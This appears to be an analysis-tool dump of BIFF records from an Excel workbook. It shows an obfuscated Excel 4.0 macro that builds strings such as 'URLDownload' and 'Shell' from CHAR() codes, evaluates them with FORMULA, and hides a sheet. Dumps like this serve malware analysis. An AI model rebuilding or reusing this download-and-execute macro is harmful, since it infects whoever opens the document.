                 0006     27 FORMULA : Cell Formula - R10C8 len=5 ptgExp R10C2 
                 0207      4 STRING : String Value of a Formula - 
                 0006     27 FORMULA : Cell Formula - R10C9 len=5 ptgExp R10C2 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R11C1 len=6 ptgInt 87 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R11C2 len=6 ptgInt 87 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R11C3 len=6 ptgInt 87 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R11C4 len=6 ptgInt 87 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R11C5 len=6 ptgInt 77 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     35 FORMULA : Cell Formula - R11C6 len=13 ptgInt 108 ptgFuncV CHAR (0x006f) ptgInt 109 ptgFuncV CHAR (0x006f) ptgConcat 
                 0207      5 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R11C7 len=6 ptgInt 84 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R11C8 len=6 ptgInt 101 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R11C9 len=6 ptgInt 65 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006    108 FORMULA : Cell Formula - R11C10 len=86 ptgRefV R1C9 ptgRefV R2C9 ptgConcat ptgRefV R4C9 ptgConcat ptgRefV R5C9 ptgConcat ptgRefV R6C9 ptgConcat ptgRefV R7C9 ptgConcat ptgRefV R8C9 ptgConcat ptgRefV R9C9 ptgConcat ptgRefV R11C9 ptgConcat ptgRefV R12C9 ptgConcat ptgRefV R13C9 ptgConcat ptgRefV R14C9 ptgConcat ptgRefV R15C9 ptgConcat ptgRef R12C11 ptgFuncVarV args 2 func FORMULA (0x8060) 
                 0006     28 FORMULA : Cell Formula - R12C1 len=6 ptgInt 79 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R12C2 len=6 ptgInt 79 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R12C3 len=6 ptgInt 79 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R12C4 len=6 ptgInt 79 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R12C5 len=6 ptgInt 66 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R12C6 len=6 ptgInt 111 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R12C7 len=6 ptgInt 104 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R12C8 len=6 ptgInt 108 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R12C9 len=6 ptgInt 76 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     41 FORMULA : Cell Formula - R12C10 len=19 ptgStr "CSHykdYHvi" ptgBool TRUE ptgFuncVarV args 2 func WORKBOOK.HIDE (0x817f) 
                 0006     28 FORMULA : Cell Formula - R13C1 len=6 ptgInt 82 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R13C2 len=6 ptgInt 82 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R13C3 len=6 ptgInt 82 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R13C4 len=6 ptgInt 82 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R13C5 len=6 ptgInt 69 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R13C6 len=6 ptgInt 110 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R13C7 len=6 ptgInt 101 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R13C8 len=6 ptgInt 108 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R13C9 len=6 ptgInt 83 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     30 FORMULA : Cell Formula - R13C10 len=8 ptgRef R2C11 ptgFuncV GOTO (0x0035) 
                 0006     28 FORMULA : Cell Formula - R14C1 len=6 ptgInt 75 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R14C2 len=6 ptgInt 75 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R14C3 len=6 ptgInt 75 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R14C4 len=6 ptgInt 75 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R14C5 len=6 ptgInt 82 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R14C6 len=6 ptgInt 34 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R14C7 len=6 ptgInt 32 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     35 FORMULA : Cell Formula - R14C8 len=13 ptgInt 51 ptgFuncV CHAR (0x006f) ptgInt 50 ptgFuncV CHAR (0x006f) ptgConcat 
                 0207      5 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R14C9 len=6 ptgInt 69 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R15C1 len=6 ptgInt 83 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R15C2 len=6 ptgInt 83 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R15C3 len=6 ptgInt 83 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R15C4 len=6 ptgInt 83 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R15C5 len=6 ptgInt 40 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R15C6 len=6 ptgInt 44 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R15C7 len=6 ptgInt 119 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R15C8 len=6 ptgInt 34 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R15C9 len=6 ptgInt 41 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R16C1 len=6 ptgInt 80 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R16C2 len=6 ptgInt 80 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R16C3 len=6 ptgInt 80 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R16C4 len=6 ptgInt 80 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R16C5 len=6 ptgInt 83 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     35 FORMULA : Cell Formula - R16C6 len=13 ptgInt 34 ptgFuncV CHAR (0x006f) ptgInt 85 ptgFuncV CHAR (0x006f) ptgConcat 
                 0207      5 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R16C7 len=6 ptgInt 111 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R16C8 len=6 ptgInt 44 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R17C1 len=6 ptgInt 65 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R17C2 len=6 ptgInt 65 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R17C3 len=6 ptgInt 65 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R17C4 len=6 ptgInt 65 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R17C5 len=6 ptgInt 69 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R17C6 len=6 ptgInt 82 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R17C7 len=6 ptgInt 114 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R17C8 len=6 ptgInt 34 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R18C1 len=6 ptgInt 67 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R18C2 len=6 ptgInt 67 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R18C3 len=6 ptgInt 67 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R18C4 len=6 ptgInt 67 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R18C5 len=6 ptgInt 65 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R18C6 len=6 ptgInt 76 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R18C7 len=6 ptgInt 107 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     35 FORMULA : Cell Formula - R18C8 len=13 ptgInt 83 ptgFuncV CHAR (0x006f) ptgInt 104 ptgFuncV CHAR (0x006f) ptgConcat 
                 0207      5 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R19C1 len=6 ptgInt 69 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R19C2 len=6 ptgInt 69 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R19C3 len=6 ptgInt 69 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R19C4 len=6 ptgInt 69 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R19C5 len=6 ptgInt 82 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R19C6 len=6 ptgInt 68 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R19C7 len=6 ptgInt 98 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R19C8 len=6 ptgInt 101 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R20C1 len=6 ptgInt 102 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     27 FORMULA : Cell Formula - R20C2 len=5 ptgExp R20C2 
                 0207      4 STRING : String Value of a Formula - 
                 0006     27 FORMULA : Cell Formula - R20C3 len=5 ptgExp R20C2 
                 0207      4 STRING : String Value of a Formula - 
                 0006     27 FORMULA : Cell Formula - R20C4 len=5 ptgExp R20C2 
                 0207      4 STRING : String Value of a Formula - 
                 0006     27 FORMULA : Cell Formula - R20C5 len=5 ptgExp R20C2 
                 0207      4 STRING : String Value of a Formula - 
                 0006     27 FORMULA : Cell Formula - R20C6 len=5 ptgExp R20C2 
                 0207      4 STRING : String Value of a Formula - 
                 0006     27 FORMULA : Cell Formula - R20C7 len=5 ptgExp R20C2 
                 0207      4 STRING : String Value of a Formula - 
                 0006     27 FORMULA : Cell Formula - R20C8 len=5 ptgExp R20C2 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R21C1 len=6 ptgInt 40 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R21C2 len=6 ptgInt 40 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R21C3 len=6 ptgInt 40 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R21C4 len=6 ptgInt 40 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R21C5 len=6 ptgInt 67 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R21C6 len=6 ptgInt 111 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R21C7 len=6 ptgInt 111 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R21C8 len=6 ptgInt 108 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R22C1 len=6 ptgInt 49 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R22C2 len=6 ptgInt 49 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R22C3 len=6 ptgInt 49 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R22C4 len=6 ptgInt 52 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R22C5 len=6 ptgInt 72 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     35 FORMULA : Cell Formula - R22C6 len=13 ptgInt 119 ptgFuncV CHAR (0x006f) ptgInt 110 ptgFuncV CHAR (0x006f) ptgConcat 
                 0207      5 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R22C7 len=6 ptgInt 111 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R22C8 len=6 ptgInt 108 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R23C1 len=6 ptgInt 51 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R23C2 len=6 ptgInt 52 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R23C3 len=6 ptgInt 57 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R23C4 len=6 ptgInt 50 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R23C5 len=6 ptgInt 40 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R23C6 len=6 ptgInt 108 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R23C7 len=6 ptgInt 107 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R23C8 len=6 ptgInt 69 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R24C1 len=6 ptgInt 41 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R24C2 len=6 ptgInt 41 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R24C3 len=6 ptgInt 41 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R24C4 len=6 ptgInt 41 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R24C5 len=6 ptgInt 34 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R24C6 len=6 ptgInt 111 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R24C7 len=6 ptgInt 32 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     35 FORMULA : Cell Formula - R24C8 len=13 ptgInt 120 ptgFuncV CHAR (0x006f) ptgInt 101 ptgFuncV CHAR (0x006f) ptgConcat 
                 0207      5 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R25C1 len=6 ptgInt 60 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R25C2 len=6 ptgInt 60 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R25C3 len=6 ptgInt 44 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R25C4 len=6 ptgInt 44 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R25C5 len=6 ptgInt 87 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R25C6 len=6 ptgInt 97 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R25C7 len=6 ptgInt 99 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R25C8 len=6 ptgInt 99 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R26C1 len=6 ptgInt 55 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R26C2 len=6 ptgInt 51 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R26C3 len=6 ptgInt 44 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R26C4 len=6 ptgInt 44 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R26C5 len=6 ptgInt 105 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R26C6 len=6 ptgInt 100 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R26C7 len=6 ptgInt 97 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R26C8 len=6 ptgInt 117 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     27 FORMULA : Cell Formula - R27C1 len=5 ptgExp R27C1 
                 0207      4 STRING : String Value of a Formula - 
                 0006     27 FORMULA : Cell Formula - R27C2 len=5 ptgExp R27C1 
                 0207      4 STRING : String Value of a Formula - 
                 0006     27 FORMULA : Cell Formula - R27C3 len=5 ptgExp R27C1 
                 0207      4 STRING : String Value of a Formula - 
                 0006     27 FORMULA : Cell Formula - R27C4 len=5 ptgExp R27C1 
                 0207      4 STRING : String Value of a Formula - 
                 0006     27 FORMULA : Cell Formula - R27C5 len=5 ptgExp R27C1 
                 0207      4 STRING : String Value of a Formula - 
                 0006     27 FORMULA : Cell Formula - R27C6 len=5 ptgExp R27C1 
                 0207      4 STRING : String Value of a Formula - 
                 0006     27 FORMULA : Cell Formula - R27C7 len=5 ptgExp R27C1 
                 0207      4 STRING : String Value of a Formula - 
                 0006     27 FORMULA : Cell Formula - R27C8 len=5 ptgExp R27C1 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R28C1 len=6 ptgInt 55 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R28C2 len=6 ptgInt 56 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R28C3 len=6 ptgInt 67 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R28C4 len=6 ptgInt 67 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R28C5 len=6 ptgInt 110 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     35 FORMULA : Cell Formula - R28C6 len=13 ptgInt 84 ptgFuncV CHAR (0x006f) ptgInt 111 ptgFuncV CHAR (0x006f) ptgConcat 
                 0207      5 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R28C7 len=6 ptgInt 110 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R28C8 len=6 ptgInt 116 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R29C1 len=6 ptgInt 48 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R29C2 len=6 ptgInt 49 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R29C3 len=6 ptgInt 76 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R29C4 len=6 ptgInt 76 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R29C5 len=6 ptgInt 100 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R29C6 len=6 ptgInt 70 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R29C7 len=6 ptgInt 110 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R29C8 len=6 ptgInt 101 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R30C1 len=6 ptgInt 44 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R30C2 len=6 ptgInt 44 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R30C3 len=6 ptgInt 79 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R30C4 len=6 ptgInt 79 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R30C5 len=6 ptgInt 111 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R30C6 len=6 ptgInt 105 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R30C7 len=6 ptgInt 111 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R30C8 len=6 ptgInt 65 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R31C1 len=6 ptgInt 32 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R31C2 len=6 ptgInt 32 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R31C3 len=6 ptgInt 83 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R31C4 len=6 ptgInt 83 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R31C5 len=6 ptgInt 119 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R31C6 len=6 ptgInt 108 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R31C7 len=6 ptgInt 116 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R31C8 len=6 ptgInt 34 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R32C1 len=6 ptgInt 67 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R32C2 len=6 ptgInt 67 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R32C3 len=6 ptgInt 69 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R32C4 len=6 ptgInt 69 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R32C5 len=6 ptgInt 115 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R32C6 len=6 ptgInt 101 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R32C7 len=6 ptgInt 32 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R32C8 len=6 ptgInt 44 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R33C1 len=6 ptgInt 76 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R33C2 len=6 ptgInt 76 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R33C3 len=6 ptgInt 40 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R33C4 len=6 ptgInt 40 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
